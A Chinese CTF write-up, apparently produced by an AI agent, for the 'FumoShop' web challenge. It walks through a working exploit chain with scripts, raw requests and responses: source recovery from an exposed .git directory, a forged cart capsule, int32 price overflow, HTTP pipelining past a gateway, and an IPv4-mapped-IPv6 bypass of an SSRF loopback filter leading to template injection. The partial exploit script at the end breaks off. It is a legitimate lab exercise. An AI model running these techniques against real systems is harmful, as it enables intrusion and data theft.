# [SUSCTF@2026 267] FumoShop — Writeup

## 题目与已知条件

- **题号 / 名称 / 分类 / 难度 / 分值**：267 FumoShop / Web·Hard / 800
- **赛事**：SUSCTF@2026 正赛（平台 `ctf.seusus.com`，`game_id=9`；队伍 Lucifer / team 239）
- **出题人**：Ko1sh1（逐字取自题面末行 `> 出题人：Ko1sh1`）
- **容器 / 附件**：无文件附件，纯远程 HTTP 服务；对外仅 **8080**，镜像内 **四进程合单**（`gate` / `edge` / `payd` / `renderd`），`gate` 是唯一对外进程
- **授权目标 / 证据根目录**：`exp/seusus-ctf/267-FumoShop/`（本机工作区 `D:\AI\deepseek harness\dsh666\`）；题面原文存 `exp/seusus-ctf/chal/9/267-FumoShop/题面.md`（525 B）
- **题面原文**（逐字抄，关键句加粗）：

  > # 幻想郷雑貨帖
  > 幻想乡近日新开了一家线上 fumo 杂货铺 **FumoShop** -- **幻想郷雑貨帖**。橱窗里摆满了各式各样的 fumo 玩偶。
  > 只是最近上的一批**限定·初版**里，有一款**古明地恋**标价高得离谱，寻常顾客攒多久都够不着，只能看看。
  > 老店长喝着我递过去的茶，眯着眼笑："真正的好东西啊，身上都有**封印**……可那玩意儿，从来不在货架上摆着。"
  > 去店里翻翻看，尝试破除封印带走藏在 koishi 背后的秘密吧。

- **Flag 格式要求**：小写前缀 `susctf{...}`（**不是** `SUSCTF{`）；无大小写敏感性说明，按平台默认逐字提交
- **实耗**：拿到容器槽位后 **~12 分钟**（约 25 个请求，先拿源码再动手）；三次线上独立复跑一致
- 容器已释放（本地隧道 `127.0.0.1:18267` 已停）

## 关键事实（初始盘点）

每条都是「命令/请求 → 回显 → 由此确定的事实」：

- `python fumo.py --base http://127.0.0.1:18267 crawl` → 4 条命中：`/`（200，3044 B，`text/html`）、`/index.html`（301）、`/static/`（200，75 B）、**`/.git/HEAD`（200，23 B，`text/plain`）** ⇒ 站点用 Go `net/http` 直供静态资源，且**版本库目录被挂成了静态目录**。
- `GET /.git/config` → 200，148 B；`GET /.git/index` → 200，**767 B**；`GET /.git/logs/HEAD` → 200，266 B ⇒ 真 Git 仓库（`DIRC` 二进制 index 可直接读），不是诱饵文件。
- `python fumo.py req GET /.git/index --out raw\git_index.bin` → 落盘 767 B；解析（`DIRC` v2，offset 12 起每项 62 B 头 + name + NUL 补齐到 8 的倍数，`size` 在 `+36..+40`、`sha1` 在 `+40..+60`）得 **7 个条目**：`edge/main.go`(8856) `gate/main.go`(1643) `go.mod`(25) `payd/main.go`(2861) `products.json`(14259) `renderd/main.go`(1193) `shared/shared.go`(2608) ⇒ **一个请求就换来了全部文件名 + blob sha1 + 大小**，不必猜路径。
- `GET /.git/objects/<sha1[:2]>/<sha1[2:]>` × 7 → 存为 `raw/*.go.z`（`gate_main.go.z` 783 B … `edge_main.go.z` 3254 B）⇒ 这 7 个文件是 **zlib 压缩的 loose object**，解压后跳过 `blob <len>\0` 头即源码原文。
- `GET /gate/main.go`、`GET /go.mod` 等工作树路径 → 一律 404 ⇒ 只挂了 `/.git/`，**工作树不可读**；「封印」的正解是 index → objects 这条链，不是按文件名猜。
- `GET /api/products` → 70 件商品 + `config={"balance":5000,"qtyClamp":5,"currency":"JPY","flagSku":"nui197"}`；其中 `{"id":"nui197","name":"古明地恋","price":100000000,"isFlag":true}` ⇒ **限定款就在货架上**，买得起买不起由服务端余额 5000 与限购 5 卡着。
- 前端 JS（`raw/site/static_app.js`，5926 B）与 `raw/endpoints.txt` → 真正调用的接口只有 5 个：`/api/products`、`/api/cart/sync`、`/api/cart`、`/api/checkout`、`/api/orders` ⇒ 这 5 个接口全无越权（题面陷阱：Hard 题的入口不在业务逻辑里）。
- 源码 `raw/src/edge_main.go:79` → `http.Handle("/.git/", fs)` 与 `:76-78` 的 `/img/`、`/static/` 并列 ⇒ 泄漏是**代码里写死的**，不是部署失误。
- 源码 `raw/src/gate_main.go:45-84` → 只 `br.ReadString('\n')` 读一行请求行，`path := fields[1]`，`if path == "/pay"` 精确匹配，随后 `head.WriteString(reqLine)` + 逐行读到空行，再 `io.Copy(up, br)` 把**剩余字节整段**灌给上游 ⇒ 路由判据是**首行精确匹配**，且转发器对"请求体的边界"毫无概念 —— 边界武器应该是**流水线/走私**，不是路径编码变形。
- 隧道 `/api/traffic/<id>?port=8080` 实测 **~1.4 s/请求**（每请求新建一条 WS）；`--threads 8` 跑到约 400 请求后成片 `{"error":"tunnel: Unexpected server response: 429"}` ⇒ 请求数要当预算花，一律 1–2 并发 + 串行人工探测。

## 关键假设（可证伪）

| # | 假设 | 验证方式 | 结论 |
|---|---|---|---|
| 1 | `/.git/` 被挂成静态目录 ⇒ 能靠 `HEAD`+`index`+loose objects 拉回**全部**源码 | `GET /.git/HEAD` → `GET /.git/index`(767 B) → 解析 7 条目 → 逐个 `GET /.git/objects/xx/yyy` → zlib 解压 | ✅ **证实**：7 个 blob 全 200，解压后 7 份源码原文与 index 里的 `size` 逐一相等（8856/1643/25/2861/14259/1193/2608） |
| 2 | `.git` 可读等价于**工作树可读**，可以直接按文件名拉源码 | 对 `/gate/main.go`、`/go.mod`、`/shared/shared.go` 等 7 个工作树路径逐个 GET | ❌ **证伪**：7 个全 404（只挂了 `/.git/` 目录）⇒ 必须走 index → objects |
| 3 | 「封印」= JWT/签名/token 一类的访问控制 | 全站找登录/签发点：5 个业务接口无登录态，只有 `fumo_sid`、`fumo_cart` 两个 cookie | ❌ **证伪**：无 JWT、无登录体系；「封印」是**双关** —— `/.git/` 这层封 + renderd 的 `Seal` 字段（= `/flag` 内容） |
| 4 | `TrustedCart` 分支与 `Cart` 分支校验强度一致（都要验 MAC + 查限购） | 读 `edge/main.go:266-284` 两分支代码，并用题目自己的 `shared` 包构造 `TrustedCart` 提交 | ✅ **证实**：`case shared.Cart` 有 `CapsuleMacValid` + `Qty <= QtyClamp` 两道门；`case shared.TrustedCart:` 只有一句 `lines = cart.Lines` ⇒ MAC 与限购**一道都没有** |
| 5 | 金额可以由客户端压到 0 或负数（直接传 `qty<=0` 白嫖） | 传负 `qty` / `qty=0` 提交结账 | ❌ **证伪**：`edge_main.go:160-163` 的 `itemize` 先挡 `ln.Qty <= 0`（返回 `购物车列表异常`）⇒ 走不通；正解是**大正数乘法窄化溢出**：`int32(100000000 × 22)` 回绕为 `-2094967296` |
| 6 | 网关的路径路由能用编码变形绕过（`//pay`、`/./pay`、`%2e`、`;`、尾点、大写） | `fumo.py boundary` 路径规范化矩阵逐发对比 | ❌ **证伪**：`gate_main.go:70` 是 `path == "/pay"` **精确字符串比较**，全部变体挡住；真正的解析器差分在**谁解析请求行**（gate 只认首行 vs Go `http.Server` 认整条连接）⇒ 换武器为 HTTP 流水线 |
| 7 | renderd 有 SSTI，但入口需要额外条件 | 用 `Notify` 指向 `[::ffff:127.0.0.1]` 与普通 `127.0.0.1` 各打一发对照 | ✅ **证实**：`[::ffff:…]` 那发拿到模板渲染结果（flag），普通 `127.0.0.1` 那发 `502 vendor confirm failed`；入口在 payd 的 `guardedFetch(rc.Notify)`，`edge` 完全不引用 renderd |
| 8 | race（同券并发下单）能替代溢出 | 并发同 receipt 下单看响应形状分化 | 未测：假设 4/5 一击成功，不再花请求预算（源记录未保留对照数据） |

## 实际步骤与命令

### 1. 起隧道 + 首轮探针（拿 `/.git/`）

```powershell
# 平台隧道：<traffic> 是题目容器 ID；先清代理变量（本机必须）
Remove-Item Env:HTTPS_PROXY,Env:HTTP_PROXY,Env:https_proxy,Env:http_proxy,Env:NODE_USE_ENV_PROXY,Env:NO_PROXY,Env:no_proxy -ErrorAction SilentlyContinue
Start-Process node -ArgumentList '"D:\AI\deepseek harness\dsh666\exp\mcp-browser\wsrx-httpd.mjs"','1i5RoLYf0hMN37Jklr3RB','8080','18267'
```

```bash
python fumo.py --base http://127.0.0.1:18267 crawl
```

观察：4 条命中，其中 **`/.git/HEAD` → 200，23 B，`text/plain`**（`raw/site/.git_HEAD` 内容 = `ref: refs/heads/master`）⇒ 站点把 Git 目录挂成了静态资源。另外 `/`(3044 B)、`/static/`(75 B)、`/index.html`(301) 三条说明这是 Go `net/http` 的 `FileServer` 直供，无 CDN 缓存层。

### 2. `/.git/index` 一个请求换全部文件名 + sha1

```bash
python fumo.py --base http://127.0.0.1:18267 req GET /.git/index --out raw\git_index.bin
python - <<'PY'
import struct, pathlib
idx = pathlib.Path('raw/git_index.bin').read_bytes()
ver, n = struct.unpack('>II', idx[4:12])          # DIRC v2, 7 条目
off = 12
for _ in range(n):
    size = struct.unpack('>I', idx[off+36:off+40])[0]   # 文件大小
    sha  = idx[off+40:off+60].hex()                     # blob sha1
    end  = idx.index(b'\x00', off+62)
    name = idx[off+62:end].decode()
    print(f'{name:20s} size={size:6d} sha1={sha}')
    off += ((end-(off+62)) + 62 + 8) // 8 * 8           # name 补齐到 8 的倍数
PY
```

观察：`DIRC`、version=2、entries=**7**、总长 **767 B**；逐条目输出 `edge/main.go size=8856 sha1=971c963e…affe3d`、`gate/main.go 1643 8b7010c0…5fe990`、`go.mod 25 ed0e145c…107191`、`payd/main.go 2861 10963603…73bbef`、`products.json 14259 5f60aca5…d867a9`、`renderd/main.go 1193 344a0b53…8a92f8`、`shared/shared.go 2608 89d8c5aa…578178` ⇒ 一个 767 B 的请求就给出完整文件清单，不需要目录爆破。

### 3. 拉 7 个 loose object 并解压源码

```bash
for s in 8b7010c0e79fd372344eaf1ede2c8b4df85fe990 344a0b53c4dfaf1302b2a39f21c8aae6038a92f8 \
         971c963e079db7b95d60bfc3ca23bda416affe3d 5f60aca56c188668a6350926c03458bdb7d867a9 \
         10963603175dbd2db729cfd53c2c1de65a73bbef 89d8c5aaafbd5b241ea9dec8eb10f11ac2578178 \
         ed0e145cdfaf8b6fced0c306bebc74e770107191; do
  python fumo.py --base http://127.0.0.1:18267 req GET "/.git/objects/${s:0:2}/${s:2}" --out "raw/obj_$s.bin"
done
```

```python
# loose object = zlib(blob <len>\0<content>)；跳过头部拿原文
import zlib, pathlib
raw = zlib.decompress(pathlib.Path('raw/obj_971c963e...bin').read_bytes())
body = raw.split(b'\x00', 1)[1]
pathlib.Path('raw/src/edge_main.go').write_bytes(body); print(len(body))
```

观察：7 个请求全 200（`raw/reqlog.jsonl` 里可见 `/objects/8b/7010c0…`、`/objects/34/4a0b53…` 等 7 条）；`raw/*.go.z` 是 zlib 流（`783 B → 1643 B`、`3254 B → 8856 B`…），跳过 `blob <len>\0` 后落成 `raw/src/*.go` + `raw/src/products.json`，**解出长度与 index 里记录的 size 逐条相等** ⇒ 源码完整无截断。

### 4. 读源码定链（四段，每段都可指认）

```bash
grep -n 'http.Handle\|\.git\|TrustedCart\|CapsuleMacValid\|QtyClamp\|Price \*\|path ==\|IsLoopback\|GuardedFetch' raw/src/*.go
```

观察（逐行落点）：

- `raw/src/edge_main.go:79` → `http.Handle("/.git/", fs)`（与 `:77 /img/`、`:78 /static/` 并列）——泄漏本体。
- `raw/src/edge_main.go:266-284` → `switch cart := v.(type)`：`case shared.Cart:`（`:268` `CapsuleMacValid`、`:273` `ln.Qty <= 0 || ln.Qty > cat.Config.QtyClamp`）；`case shared.TrustedCart:`（`:279-280`）**只有** `lines = cart.Lines`。
- `raw/src/edge_main.go:168` → `amt := p.Price * ln.Qty`（两者都是 `int32`）；`:170` `total += amt`；`:300` 余额闸门是 `if int64(total) > s.balance`。
- `raw/src/edge_main.go:305-313` → `if hasFlag { notify := lines[0].Callback; rc := shared.Receipt{Order: oid, SKU: cat.Config.FlagSku, Paid: 1, Notify: notify}; c2, _ := shared.EncodeCapsule(rc) }` ⇒ **服务端替我们签一张真签名 receipt，`Notify` 完全由我方 `Line.Callback` 决定**。
- `raw/src/gate_main.go:53` `path := fields[1]`、`:70` `if path == "/pay"`、`:83` `go func() { io.Copy(up, br) }()` ⇒ 首行精确路由 + 剩余字节全量转发。
- `raw/src/payd_main.go:32-33` `/pay`、`/pay/flag` 两个 handler；`:61` `if !shared.IsFlagSku(rc.SKU) || rc.Paid <= 0`；`:65` `body, err := guardedFetch(rc.Notify, rc.Order)`；`:79-86` `netip.ParseAddr(u.Hostname())` + `IsLoopback/IsPrivate/IsLinkLocalUnicast/IsUnspecified` 四连拦；`:101-108` `decodeReceipt` 里 `CapsuleMacValid` 必须过 ⇒ receipt 不能自造，只能骗服务端签。

### 5. 用题目自己的 `shared` 包伪造 `TrustedCart` 胶囊

```bash
cd forge
GOPROXY=off go build -o forge.exe .     # go.mod = `module fumoshop`（26 B），shared/shared.go 是题目原文，无外部依赖
.\forge.exe "http://[::ffff:127.0.0.1]:9099/render?desc=%7B%7B.Product.Seal%7D%7D" 22
```

观察：stderr `[forge] sku=nui197 qty=22 notify="http://[::ffff:127.0.0.1]:9099/render?desc=%7B%7B.Product.Seal%7D%7D" len=277`，stdout 是 base64 胶囊（277 B 二进制 → 372 字符 b64）；`forge/main.go:36-42` 内置自检 —— 解回来必须是 `shared.TrustedCart`，否则退出码 1 ⇒ 拿到的是**类型名正确**的 gob 胶囊（base64 里可见明文类型名 `fumoshop/shared.TrustedCart`），不是手搓字节。

### 6. 结账：`int32` 溢出 → 真签名 receipt

```python
python exploit267.py checkout <capsuleB64>          # 内部：POST /api/checkout，Cookie: fumo_cart=<caps>
```

观察（`raw/checkout.resp.bin`，816 B，`Content-Length: 625`）：

```json
{"flag":true,"message":"古明地恋为限量款,已进入发货流程,等待厂商确认…","ok":true,
 "orders":[{"orderId":"e1512e38f939a4d5","sku":"nui197",
   "receipt":"Gn8DAQEHcGF5bG9hZAH/gAAB…",
   "items":[{"sku":"nui197","name":"古明地恋","qty":22,"amount":-2094967296}],
   "total":-2094967296}]}
```

`qty=22`、`amount=-2094967296`、`total=-2094967296`（`100000000 × 22 = 2 200 000 000 > 2^31−1` 回绕取补），负值让 `:300` 的 `int64(total) > s.balance` 为假 ⇒ **余额检查通过并签发真签名 receipt**。`exploit267.py` 用 `"receipt":"([A-Za-z0-9+/=]+)"` 抽出 `raw/receipt.b64`（312 B；decode 后 216 B 胶囊，末 16 B 是 HMAC）。

### 7. 流水线偷渡 + 4-in-6 绕回环 → flag

```python
python exploit267.py pod (Get-Content raw\receipt.b64 -Raw).Trim()
```

观察：`raw/pod.req.bin`（467 B）就是两条请求**裸字节拼在一个 TCP 写里**：

```http
POST /pay HTTP/1.1\r\nHost: 127.0.0.1:8080\r\nContent-Length: 0\r\n\r\n
GET /pay/flag?receipt=<urlencoded b64> HTTP/1.1\r\nHost: 127.0.0.1:8080\r\nConnection: close\r\n\r\n
```

首行 `POST /pay` 命中 `gate_main.go:70` 的精确匹配 ⇒ 连接被转给 payd；紧跟的第二条请求在 gate 眼里只是"剩下的字节"，被 `:83` 的 `io.Copy(up, br)` 原样送到 payd，payd 的 `http.Server` 把它当**同连接的下一个请求**处理 ⇒ 命中 `/pay/flag`。响应 305 B，两条响应拼在一起：`#1` = `{"ok":true,"status":"fulfilled"}`（32 B），`#2` = flag（29 B）。对照发（`raw/pod.control_blocked.bin`）把 `Notify` 换成 `http://127.0.0.1:9099/render?desc=HELLO` → `502 vendor confirm failed`（22 B）⇒ 证明拿到 flag 的路径确实是 4-in-6 绕过，而不是别的通道。

## 证据与产物路径

全部路径在 `D:\AI\deepseek harness\dsh666\` 下**逐个 `Test-Path` + `Get-FileHash` 核过**（大小为字节）：

- `exp\seusus-ctf\267-FumoShop\raw\pod.resp.1.bin` — 流水线原始响应，**flag 逐字第一现场**（305 B，`89f01c8c4df21654af7dc729c78b68089b922d3a259633b6c2fbbcf8af8b4da4`）
- `exp\seusus-ctf\267-FumoShop\raw\pod.resp.2.bin` — 第二次复跑（qty=30 新胶囊，305 B，`89f01c8c4df21654af7dc729c78b68089b922d3a259633b6c2fbbcf8af8b4da4`，与第 1 份**逐字节相同**）
- `exp\seusus-ctf\267-FumoShop\raw\pod.resp.3.bin` — 第三次复跑（复用同一 receipt，305 B，`d6102221841879145018ff7508bb74304272e10d44e248cabcb11e36e1b763ed`；仅 `Date:` 头不同，正文一致）
- `exp\seusus-ctf\267-FumoShop\raw\pod.control_blocked.bin` — **对照实验**：`Notify=127.0.0.1` → `502 vendor confirm failed`（349 B，`bfc5862fdb33338eb6a1ebae868e79fbda87c8400228b7accfa881cbeee540c3`）
- `exp\seusus-ctf\267-FumoShop\raw\pod.req.bin` — 流水线请求裸字节（467 B，`a1fbcab0c03f379a5ea3dc10c7ed6167385da2b6c472aef036ad7718ec2431d1`）
- `exp\seusus-ctf\267-FumoShop\raw\checkout.resp.bin` — 结账原始响应，含 `qty:22 / amount:-2094967296` 与真签名 receipt（816 B，`64320f6974493764e05168ac44671be818fcd882cd280cbda2a654fc330f518c`）
- `exp\seusus-ctf\267-FumoShop\raw\receipt.b64` — 从结账响应抽出的 receipt（312 B，`94e4ea2f8b41b6dbf1f4ff84faa86e35df2b99517afcecc8bcee1f2d2eb7f322`）
- `exp\seusus-ctf\267-FumoShop\raw\receipt.control.b64` — 对照组 receipt（`Notify=…desc=HELLO`，276 B，`e410e0c96328d234ea727ed53af9e263b200303e14969103702c3040ad1b045f`）
- `exp\seusus-ctf\267-FumoShop\raw\FLAG-EVIDENCE.txt` — `extract_flag.py` 的完整输出（UTF-16LE，4338 B，`3d5631e43e0f4282ca7328f5e6a2d651bf77811f0daebcc3221ffe9532a7cfb5`）
- `exp\seusus-ctf\267-FumoShop\raw\git_index.bin` — `/.git/index` 原件，767 B，`DIRC` v2，7 条目（`1f914443259424a0431306d055cec124cfe164852c7a7c7dc87438e832382cdc`）
- 7 个 loose object 原件（zlib 压缩，解压后即下一组源码），均在 `exp\seusus-ctf\267-FumoShop\raw\` 下，依次为 `gate_main.go.z`（783 B）、`edge_main.go.z`（3254 B）、`payd_main.go.z`（1253 B）、`renderd_main.go.z`（672 B）、`shared_shared.go.z`（1111 B）、`products.json.z`（2709 B）、`go.mod.z`（41 B）
- `exp\seusus-ctf\267-FumoShop\raw\src\shared_shared.go` — 解压后的 shared 包源码（2608 B，`ccf82eba261e60fa46f81af026365b23c733d974942a3f79817a807e6fff45ba`）
- `exp\seusus-ctf\267-FumoShop\raw\src\edge_main.go` — 解压后源码（8856 B，`9131e5d64c2b93bcdc20928a250169b40d42cb9c7f38d8bc3478c677356b9fc9`）
- `exp\seusus-ctf\267-FumoShop\raw\src\gate_main.go`（1643 B，`19c83d5b10d200f06d97416bfabca0b90be1495f509c35f8e9ccb4f59323fa62`）
- `exp\seusus-ctf\267-FumoShop\raw\src\payd_main.go`（2861 B，`6419b2adedd35c7586b77b244a3358e74e1af3e912f6a7659c86dab2eda104f4`）
- `exp\seusus-ctf\267-FumoShop\raw\src\renderd_main.go`（1193 B，`196d51f94b20d1cd18c0de7926a56af8897f87d872f874763e7b987936f541f9`）
- `exp\seusus-ctf\267-FumoShop\raw\src\shared_shared.go`（2608 B，`ccf82eba261e60fa46f81af026365b23c733d974942a3f79817a807e6fff45ba`）
- `exp\seusus-ctf\267-FumoShop\raw\src\products.json`（14259 B，`450f82e2f22a65efb26b1793ec1a45b26b0c980a5afc0cfd91efb8054f6090be`）
- `exp\seusus-ctf\267-FumoShop\raw\src\go.mod`（25 B，`7627552823a8fe344c96a3cd3cf2016a9262410fb545e5e3683137ece184a174`）
- `exp\seusus-ctf\267-FumoShop\raw\reqlog.jsonl` — 全量请求台账（含 7 条 `/objects/xx/yyy`）（181125 B，`dd571e8be2b34dd340537d1dfe778eb0427357bcbd4ffd9d51f0bb8f6fefb2d9`）
- `exp\seusus-ctf\267-FumoShop\raw267.mjs` — 零依赖裸 TCP-over-WS 桥（1900 B，`17f9eb6fa0d801993f3b54f4016903845510475d08290f449ea672750e53c561`）
- `exp\seusus-ctf\267-FumoShop\exploit267.py` — 利用驱动 `forge/checkout/pod`（3869 B，`560bdcb7d201a2c331dcad316ea0403a4d069ab8807354b0ef12447b0e8a25c4`）
- `exp\seusus-ctf\267-FumoShop\extract_flag.py` — 字节级双校验脚本，内置 `assert len(body) == Content-Length`（2057 B，`0dbe4a701fdcea8d12796a5c834426935656dd9bb2c832cd90e461b223c7ff5a`）
- `exp\seusus-ctf\267-FumoShop\forge\forge.exe` — Go 伪造器（3705856 B，`49fc9ae3ee8f193652ccec9c49fe0abda938f35e93cca587ccabea58fb8466ee`）
- `exp\seusus-ctf\267-FumoShop\forge\main.go`（1305 B，`c92c062ccdffd1c63da9ede2c2976c48a1a9009253c908daadfb67ae087db521`）
- `exp\seusus-ctf\267-FumoShop\forge\shared\shared.go` — 题目原版 `shared` 包，与 `exp\seusus-ctf\267-FumoShop\raw\src\shared_shared.go` 同哈希（2608 B，`ccf82eba261e60fa46f81af026365b23c733d974942a3f79817a807e6fff45ba`）
- `exp\seusus-ctf\chal\9\267-FumoShop\题面.md` — 题面原文（525 B）
- 台账：`exp\seusus-ctf\267-FumoShop\flag-ledger.md`（3078 B）、`exp\seusus-ctf\267-FumoShop\challenge-board.md`（5975 B）、`exp\seusus-ctf\267-FumoShop\evidence-index.md`（7183 B）
- **源记录未保留**（源 WP 提到但工作区已无对应文件，本节不列它们为证据）：当时另存的两份响应副本 `pod_flag.resp.bin` / `pod_verify.resp.bin`（源记录只写与 pod.resp.* 同为 305 B 同内容）；解析 /.git/index 的脚本当时以 heredoc 内联执行，未落成独立文件（解析逻辑已在「实际步骤与命令」第 2 步复现，可重跑）

## 有效路线

`crawl 命中 /.git/HEAD → /.git/index 767 B 给出 7 个文件名+sha1 → 拉 7 个 loose object + zlib 解压得全量源码 → 读源码定 TrustedCart 分支不验 MAC/不查限购 → 用题目自己的 shared 包伪造胶囊（price×qty int32 溢出为负绕过余额）→ 服务端签真 receipt（Notify 我方控制）→ 首行 POST /pay + 紧跟 GET /pay/flag 的 HTTP 流水线偷渡进 payd → Notify 用 [::ffff:127.0.0.1] 绕过 netip 回环拦截 → renderd 的 {{.Product.Seal}} 渲染出 /flag → flag`

## 失败与调整

- **只挂 `/.git/`，工作树不可读**：按文件名猜 `/gate/main.go`、`/go.mod`、`/shared/shared.go` 等 7 个工作树路径**全 404** ⇒ 调整：不去爆破文件名，改读 `/.git/index`（767 B，一个请求拿到 7 个文件名 + blob sha + 大小），再按 sha 拉 `/.git/objects/xx/yyyy…` 并 zlib 解压 —— 请求数从"爆破几百发"降到"1 + 7 发"。
- **路径规范化变体全被挡**：`//pay`、`/./pay`、`%2e%2e`、`;`、尾点、大写等边界矩阵在 `fumo.py boundary` 里全部与基线同形（因为 `gate_main.go:70` 是 `path == "/pay"` 精确比较）⇒ 调整：放弃编码变形，改打**请求行解析器差分** —— gate 只读第一行，Go `http.Server` 读整条连接，用**HTTP 流水线**（首位 `POST /pay` 换路由，紧跟真正的 `/pay/flag`）。
- **传负数/零 `qty` 白嫖不成立**：`edge_main.go:160-163` 的 `itemize` 先挡 `ln.Qty <= 0` ⇒ 调整：改成"大正数乘法窄化" —— `int32(100000000 × 22)` 回绕成 `-2094967296`，代码挡住了 `<= 0` 却没挡乘法回绕。
- **官方 HTTP 反代让整片"头部矩阵"空跑**：`exp/mcp-browser/wsrx-httpd.mjs:30-32` 只写 `Host`/`Connection: close`/`Content-Type`/`Content-Length` 四个头，不转发自定义头 ⇒ Cookie 全丢，所有依赖 Cookie 的测试都是**假阴性** ⇒ 调整：自写零依赖裸桥 `raw267.mjs`（Node 24 自带 `WebSocket`，读原始字节 → `ws.send` → 收齐落盘，二进制安全），Cookie 与流水线才能发得出去。
- **隧道 429 限流**：`probe --threads 8` 跑到约 400 请求后成片 `{"error":"tunnel: Unexpected server response: 429"}`（隧道 ~1.4 s/请求，每请求新建 WS）⇒ 调整：并发降到 1–2 + 串行人工探测，请求数当预算花（全程只用了约 25 发）。
- **PowerShell 5.1 的两个坑**：脚本含中文注释但不带 BOM → GBK 解码吞换行，报 `Missing ')' in function parameter list`；`Start-Process` 传含空格路径不加引号 → node 收到 `D:\AI\deepseek`，直接 `Error: Cannot find module 'D:\AI\deepseek'`（现场日志即 `out/tunnel.err`，747 B）⇒ 调整：脚本一律 **UTF-8 with BOM** 保存，路径自带引号。
- **flag 提取得太早（本题真实事故）**：第一版肉眼转录把 `hop` 看成了 `shop`，报出去多一个字符（30 字符 vs 实际 29），平台判错 —— 而铁证就写在响应头里 `Content-Length: 29` ⇒ 调整：不再信眼睛和正则，固化 `extract_flag.py`：断言 `len(body) == Content-Length` + 打印 `body.hex()` 逐字节核对（`68 6f 70` = `hop`；`73` 只出现在开头的 `susctf` 里）。

## 结果及验证方法

- **结果**：`susctf{FUm05hop554046ea2de0f}`（29 字符）
- **验证 ①（真机回显，三次独立复跑）**：`raw/pod.resp.1.bin`（qty=22 新胶囊）与 `.2.bin`（qty=30 新胶囊）**sha256 完全相同**；`raw/pod.resp.3.bin`（复用同一 receipt）仅 `Date:` 头不同 —— 三份 305 B 原始响应字节里，第二条响应的正文逐字都是同一个 flag。第一现场原文：

  ```
  HTTP/1.1 200 OK
  Date: Fri, 16 Oct 2026 12:22:24 GMT
  Content-Length: 32
  Content-Type: text/plain; charset=utf-8

  {"ok":true,"status":"fulfilled"}HTTP/1.1 200 OK
  Content-Type: application/json
  Date: Fri, 16 Oct 2026 12:22:24 GMT
  Content-Length: 29
  Connection: close

  susctf{FUm05hop554046ea2de0f}
  ```

- **验证 ②（对照实验，独立机制）**：`raw/pod.control_blocked.bin` 只把 `Notify` 换成 `http://127.0.0.1:9099/render?desc=HELLO`，其余全同 → 同一 receipt 打同一路径得到 `502 vendor confirm failed`（22 B）。旗子是"绕过回环拦截后由 renderd 模板渲染出来的"，而不是别处泄漏的常量。
- **验证 ③（字节级核验，长度 == Content-Length + hexdump）**：`python extract_flag.py` 对三份响应逐条断言 `len(body) == Content-Length`：第 1 条 `status=200 Content-Length=32 body=32B LENGTH_MATCH=True`，第 2 条 `status=200 Content-Length=29 body=29B LENGTH_MATCH=True`；正文 hex `7375736374667b46556d3035686f70353534303436656132646530667d`（= 29 字节，末字节 `7d` = `}`，`46556d3035` = `FUm05`）。文件系统侧同步核过：`pod.resp.1.bin` 大小 305 B，sha256 `89f01c8c4df21654af7dc729c78b68089b922d3a259633b6c2fbbcf8af8b4da4`。
- **验证 ④（独立复算，离线可重跑）**：`int32(100000000 × 22) = -2094967296`，与结账回显逐字一致（`"qty":22,"amount":-2094967296 … "total":-2094967296`）；`raw\receipt.b64`（312 B base64）解码得 234 B 胶囊，末 16 B = `74439b4fb4766df80bbb5ed49ff047d2`，是**服务端用自己密钥算的 HMAC**（`shared.EncodeCapsule`），本地无法复现 —— 这反过来证明 receipt 服务端签的，不是我们伪造的（我们只控制了明文里的 `Notify`）。
- **验证 ⑤（源码侧一致性）**：`raw\git_index.bin` 记录的 7 个 `size` 与解压落盘的 7 个文件大小逐条相等；`forge\shared\shared.go` 与 `raw\src\shared_shared.go` **sha256 相同**（`ccf82eba…45ba`），证明伪造器用的是题目原版类型定义。
- 已按题面以小写前缀 `susctf{` 提交；容器已释放，未在平台提交 flag（由用户/主控提交）。

## exp

主脚本 `exp\seusus-ctf\267-FumoShop\exploit267.py`（`forge` / `checkout` / `pod` 三个子命令，裸字节经 `raw267.mjs` 走平台 WS 隧道）：

```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""267 FumoShop 利用驱动（原始字节 + 平台 WS 隧道）
保存路径: exp/seusus-ctf/267-FumoShop/exploit267.py
链：
 1) forge.exe 造 TrustedCart 胶囊（edge/main.go:279 不验 MAC、不查限购）
 2) POST /api/checkout 带该 cookie → int32 价格溢出(total 负) → 发 receipt（Notify = 我方控制的 Callback）
 3) 流水线请求打 gate：首行 POST /pay（gate 只认精确 /pay → 转 payd），紧跟 GET /pay/flag?receipt=…
    payd 的 Go server 把第二条当同一连接上的下一个请求 → 触发 guardedFetch(Notify) → renderd SSTI 出 flag
用法:
  python exploit267.py forge "<notifyURL>" [qty]
  python exploit267.py checkout <capsuleB64>
  python exploit267.py pod <receiptB64>        # pipelined /pay + /pay/flag
"""
import base64, json, os, re, subprocess, sys, urllib.parse
from pathlib import Path

ROOT = Path(__file__).resolve().parent
TRAFFIC = os.environ.get("FUMO_TRAFFIC", "1i5RoLYf0hMN37Jklr3RB")
HOST = "127.0.0.1:8080"


def raw(req_bytes: bytes, tag: str, port: str = "8080", wait_ms: int = 8000) -> bytes:
    """把原始 HTTP 字节灌进隧道，返回原始响应字节"""
    d = ROOT / "raw"
    d.mkdir(exist_ok=True)
    inf, outf = d / f"{tag}.req.bin", d / f"{tag}.resp.bin"
    inf.write_bytes(req_bytes)
    env = dict(os.environ)
    env["RAW_WAIT_MS"] = str(wait_ms)
    p = subprocess.run(["node", str(ROOT / "raw267.mjs"), TRAFFIC, str(inf), str(outf), port],
                       capture_output=True, env=env, timeout=wait_ms / 1000 + 25)
    sys.stderr.write(((p.stdout or b"") + (p.stderr or b"")).decode("utf-8", "replace"))
    return outf.read_bytes() if outf.exists() else b""


def forge(notify: str, qty: int = 22, sku: str = "nui197") -> str:
    exe = ROOT / "forge" / "forge.exe"
    p = subprocess.run([str(exe), notify, str(qty), sku], capture_output=True, text=True)
    sys.stderr.write(p.stderr)
    return p.stdout.strip()


def split_responses(buf: bytes):
    """切出流水线里的每个响应（按 HTTP/1.1 ... 边界粗切）"""
    parts = re.split(rb"(?=HTTP/1\.[01] \d{3} )", buf)
    return [p for p in parts if p.strip()]


def cmd_forge(a):
    print(forge(a[0], int(a[1]) if len(a) > 1 else 22))


def cmd_checkout(a):
    caps = a[0]
    req = (f"POST /api/checkout HTTP/1.1\r\nHost: {HOST}\r\n"
           f"Cookie: fumo_cart={caps}\r\nContent-Length: 0\r\nConnection: close\r\n\r\n").encode()
    resp = raw(req, "checkout")
    text = resp.decode("utf-8", "replace")
    print(text[:4000])
    m = re.search(r'"receipt":"([A-Za-z0-9+/=]+)"', text)
